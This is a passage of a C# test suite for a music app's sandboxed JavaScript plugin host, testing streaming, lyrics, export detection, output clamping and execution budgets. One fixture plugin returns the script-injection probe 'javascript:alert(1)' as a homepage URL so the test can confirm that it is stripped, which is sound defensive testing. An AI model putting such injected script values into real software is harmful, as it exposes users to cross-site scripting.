            Assert(radioSearch.Items.Count == 1 && radioSearch.Items[0].IsLiveStream, "Expected live radio search hit.");

            // GetCollection + GetTrack
            var col = await odProvider.GetCollectionAsync(odSession, "album", "alb-1", null, 50, CancellationToken.None);
            Assert(col.Meta.Title == "Orbit" && col.Tracks.Count == 2, "Expected album collection with 2 tracks.");
            var track = await odProvider.GetTrackAsync(odSession, "trk-1", CancellationToken.None);
            Assert(track is { Title: "Starlight", DurationMs: 215000 }, "Expected GetTrack metadata.");

            // ResolveStream (FLAC quality + HTTP Range read) & LiveStream (CanSeek=false, Length=-1)
            var flacStream = await odProvider.ResolveStreamAsync(odSession, "trk-1", "flac", null, "play", CancellationToken.None);
            Assert(flacStream.Quality == "flac" && flacStream.CanSeek && !flacStream.IsLiveStream, "Expected seekable FLAC stream.");
            await using (var resp = await odProvider.OpenResolvedMediaAsync(odSession, flacStream, 0, 3, true, CancellationToken.None))
            {
                Assert(resp.Message.StatusCode == HttpStatusCode.PartialContent, "Expected 206 Partial Content for FLAC stream.");
                byte[] magic = new byte[4];
                await resp.Stream.ReadExactlyAsync(magic);
                Assert(Encoding.ASCII.GetString(magic) == "fLaC", "Expected fLaC magic bytes.");
            }

            var liveStream = await odProvider.ResolveStreamAsync(odSession, "rad-1", null, null, "play", CancellationToken.None);
            Assert(liveStream.IsLiveStream && !liveStream.CanSeek && liveStream.Length == -1, "Expected non-seekable live stream metadata.");
            await using (var liveResp = await odProvider.OpenResolvedMediaAsync(odSession, liveStream, null, null, true, CancellationToken.None))
            {
                using var ms = new MemoryStream();
                await liveResp.Stream.CopyToAsync(ms);
                Assert(ms.ToArray().SequenceEqual(liveChunk), "Live radio stream payload mismatch.");
            }

            // Cover & Lyrics through HostHttpProxy
            await using (var coverResp = await odProvider.OpenCoverAsync(odSession, "/api/cover/c1", "trk-1", CancellationToken.None))
            {
                using var ms = new MemoryStream();
                await coverResp.Stream.CopyToAsync(ms);
                Assert(ms.ToArray().SequenceEqual(pngBytes), "Online cover bytes mismatch.");
            }
            var lyrics = await odProvider.ReadLyricsAsync(odSession, "trk-1", CancellationToken.None);
            Assert(lyrics.Count == 1 && lyrics[0].Contains("trk-1"), "Online lyrics mismatch.");

            // Mock Resolver E2E (matched + unmatched)
            var resProvider = new JintMusicSourceProvider(scan.Payloads["sample.stream-resolver"], pool, proxy);
            var resSource = new WebDavSource { Id = 89, Kind = RemoteSourceKind.Plugin, ProviderId = "sample.stream-resolver", BaseUri = baseUrl, Enabled = true,
                ApprovedPermissionsHash = resProvider.Descriptor.PermissionsHash };
            var resCtx = new SourceConnectionContext(resSource, new Dictionary<string, string>(), new Dictionary<string, string>(), "dev", "en");
            var resSession = await resProvider.AuthenticateAsync(resCtx, CancellationToken.None);
            await resProvider.ProbeAsync(resSession, CancellationToken.None);

            var resolvedHit = await resProvider.ResolveByMetadataAsync(resSession, new OnlineStreamMetadataQuery("Starlight", "Luna", "Orbit", 215000, "flac"), CancellationToken.None);
            Assert(resolvedHit is { Quality: "flac", CanSeek: true } && resolvedHit.Length == flacAudio.Length, "Mock resolver should match Starlight.");
            var resolvedMiss = await resProvider.ResolveByMetadataAsync(resSession, new OnlineStreamMetadataQuery("Unknown Song", "Nobody"), CancellationToken.None);
            Assert(resolvedMiss is null, "Mock resolver should return null on 404 miss.");

            Console.WriteLine("PASS Mock OnDemand + Live Radio + Stream Resolver E2E");
        }
        finally
        {
            await app.StopAsync();
        }
    }

    private static async Task TestReviewHardeningAsync(string tempRoot)
    {
        string root = Path.Combine(tempRoot, "review_hardening");

        // 1. AST-based HasExport: comments must NOT cause false positives, and `export * from` MUST resolve!
        string commentDir = Path.Combine(root, "comment.only");
        Directory.CreateDirectory(commentDir);
        File.WriteAllText(Path.Combine(commentDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "comment.only",
          "version": "1.0.0",
          "name": { "default": "Comment Only" },
          "entry": "source.js",
          "catalogMode": "ondemand",
          "permissions": { "usesUserBaseUri": false, "allowPrivateNetwork": false, "hosts": ["example.test"] },
          "capabilities": { "onDemand": { "browse": true } }
        }
        """);
        File.WriteAllText(Path.Combine(commentDir, "source.js"), """
        // authenticate is intentionally omitted; resolveCover is not implemented here.
        export async function probe() { return { ok: true }; }
        export function resolveStream() {}
        export async function browse() {
          const items = [];
          for (let i = 0; i < 250; i++) {
            items.push({ id: 'id-' + i, kind: 'track', title: 'T'.repeat(700), isPlayable: true, homepageUrl: 'javascript:alert(1)' });
          }
          return { items };
        }
        export async function spin() {
          let sum = 0;
          for (let i = 0; i < 1000; i++) sum += i;
          return { sum };
        }
        """);

        string reexportDir = Path.Combine(root, "reexport.star");
        Directory.CreateDirectory(reexportDir);
        File.WriteAllText(Path.Combine(reexportDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "reexport.star",
          "version": "1.0.0",
          "name": { "default": "Reexport Star" },
          "entry": "index.js",
          "catalogMode": "ondemand",
          "permissions": { "usesUserBaseUri": false, "allowPrivateNetwork": false, "hosts": ["example.test"] },
          "capabilities": { "covers": true, "onDemand": { "browse": true } }
        }
        """);
        File.WriteAllText(Path.Combine(reexportDir, "impl.js"), """
        export async function probe() { return { ok: true }; }
        export function resolveStream() {}
        export function browse() { return { items: [] }; }
        export async function resolveCover() { return null; }
        """);
        File.WriteAllText(Path.Combine(reexportDir, "index.js"), """
        export * from './impl.js';
        """);

        var scan = new SourcePluginScanner(new Version(2, 0, 0, 0)).Scan(root);
        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);

        var commentPayload = scan.Payloads["comment.only"];
        Assert(!pool.HasExport(commentPayload, "authenticate"), "Comments mentioning 'authenticate' must not trigger HasExport false positive.");
        Assert(!pool.HasExport(commentPayload, "resolveCover"), "Comments mentioning 'resolveCover' must not trigger HasExport false positive.");
        Assert(pool.HasExport(commentPayload, "probe"), "Declared export 'probe' must be detected.");

        var reexportPayload = scan.Payloads["reexport.star"];
        Assert(pool.HasExport(reexportPayload, "probe"), "Re-exported 'probe' via `export *` must be detected.");
        Assert(pool.HasExport(reexportPayload, "resolveCover"), "Re-exported 'resolveCover' via `export *` must be detected.");
        Assert(!pool.HasExport(reexportPayload, "authenticate"), "Absent export must remain false across `export *`.");

        // 2. Pooled slot budget reconfiguration: warm slot with large budget, then tighten on same slot!
        var src = new WebDavSource { Id = 91, Kind = RemoteSourceKind.Plugin, ProviderId = "comment.only", Enabled = true,
            ApprovedPermissionsHash = commentPayload.Descriptor.PermissionsHash };
        var ctx = new SourceConnectionContext(src, new Dictionary<string, string>(), new Dictionary<string, string>(), "dev", "en");
        var provider = new JintMusicSourceProvider(commentPayload, pool, proxy);
        var session = await provider.AuthenticateAsync(ctx, CancellationToken.None);
        await provider.ProbeAsync(session, CancellationToken.None); // warms Interactive lane with default 500k budget

        // Clamping & HomepageUrl scheme sanitization check
        var page = await provider.BrowseAsync(session, null, null, 100, CancellationToken.None);
        Assert(page.Items.Count == 200, $"Expected 250 items clamped to 200, got {page.Items.Count}.");
        Assert(page.Items[0].Title.Length == 512, $"Expected 700-char title clamped to 512, got {page.Items[0].Title.Length}.");
        Assert(page.Items[0].HomepageUrl == string.Empty, "Non-http(s) HomepageUrl must be stripped.");

        // Same Interactive pooled slot now invokes spin() with tight statement budget (100) -> MUST throw PluginTimeout!
        await AssertThrowsCodeAsync(
            () => pool.InvokeRawJsonAsync(commentPayload, "spin", new PluginInvocationEnvelope(), ctx, CancellationToken.None,
                maxStatements: 100, lane: PluginExecutionLane.Interactive),
            "PluginTimeout",
            "Reused pooled Jint slot must enforce tightened per-invocation statement budget");

        // 3. ExpiringStreamOpener: initialStream skips redundant first resolveStream, and AuthenticationFailed in resolveStream invalidates & retries!
        var clock = new MutableTimeProvider(DateTimeOffset.UtcNow);
        var initialMedia = new ResolvedMediaStream(
            Url: new Uri("https://example.test/a.flac"),
            Method: "GET",
            Headers: new Dictionary<string, string>(),
            CanSeek: true,
            Length: 100,
            ETag: "",
            Modified: null,
            Extension: "flac",
            ExpiresAtUtc: clock.GetUtcNow().AddMinutes(10),
            FollowRedirects: true);
        int resolveCount = 0;
        int authInvalidations = 0;
        var seededOpener = new ExpiringStreamOpener(
            resolveStream: (_, _) =>
            {
                resolveCount++;
                return Task.FromResult(initialMedia);
            },
            openResolved: (_, _, _, _, _) => Task.FromResult(new WebDavResponse(new HttpResponseMessage(HttpStatusCode.OK), new MemoryStream([1, 2, 3]), new SemaphoreSlim(0, 1), null)),
            onAuthenticationFailed: () => authInvalidations++,
            clock: clock,
            initialStream: initialMedia);
        await using (await seededOpener.OpenAsync(null, null, true, CancellationToken.None)) { }
        Assert(resolveCount == 0, $"Seeded ExpiringStreamOpener must not re-resolve on first OpenAsync (got {resolveCount}).");

        int authResolveAttempts = 0;
        var authRetryOpener = new ExpiringStreamOpener(
            resolveStream: (_, _) =>
            {
                if (++authResolveAttempts == 1) throw new WebDavException("AuthenticationFailed");
                return Task.FromResult(initialMedia);
            },
            openResolved: (_, _, _, _, _) => Task.FromResult(new WebDavResponse(new HttpResponseMessage(HttpStatusCode.OK), new MemoryStream([1, 2, 3]), new SemaphoreSlim(0, 1), null)),
            onAuthenticationFailed: () => authInvalidations++,
            clock: clock);
        await using (await authRetryOpener.OpenAsync(null, null, true, CancellationToken.None)) { }
        Assert(authResolveAttempts == 2 && authInvalidations == 1,
            $"AuthenticationFailed inside resolveStream must invalidate session once and retry (attempts={authResolveAttempts}, invalidations={authInvalidations}).");

        Console.WriteLine("PASS Review Hardening (AST HasExport, Pooled Budget Reconfig, Clamping, Seeded/AuthRetry ExpiringStreamOpener)");
    }

    private static async Task AssertThrowsCodeAsync(Func<Task> action, string expectedCode, string scenario)
    {
        try
        {
            await action();
        }
        catch (WebDavException ex) when (ex.Code == expectedCode)
        {
            return;
        }
        catch (WebDavException ex)
        {
            throw new Exception($"{scenario}: expected WebDavException('{expectedCode}'), got '{ex.Code}'.");
        }
        throw new Exception($"{scenario}: expected WebDavException('{expectedCode}'), but succeeded.");
    }

    private sealed class MutableTimeProvider(DateTimeOffset start) : TimeProvider
    {
        private DateTimeOffset _now = start;
        public override DateTimeOffset GetUtcNow() => _now;
        public void Advance(TimeSpan delta) => _now += delta;
    }
}
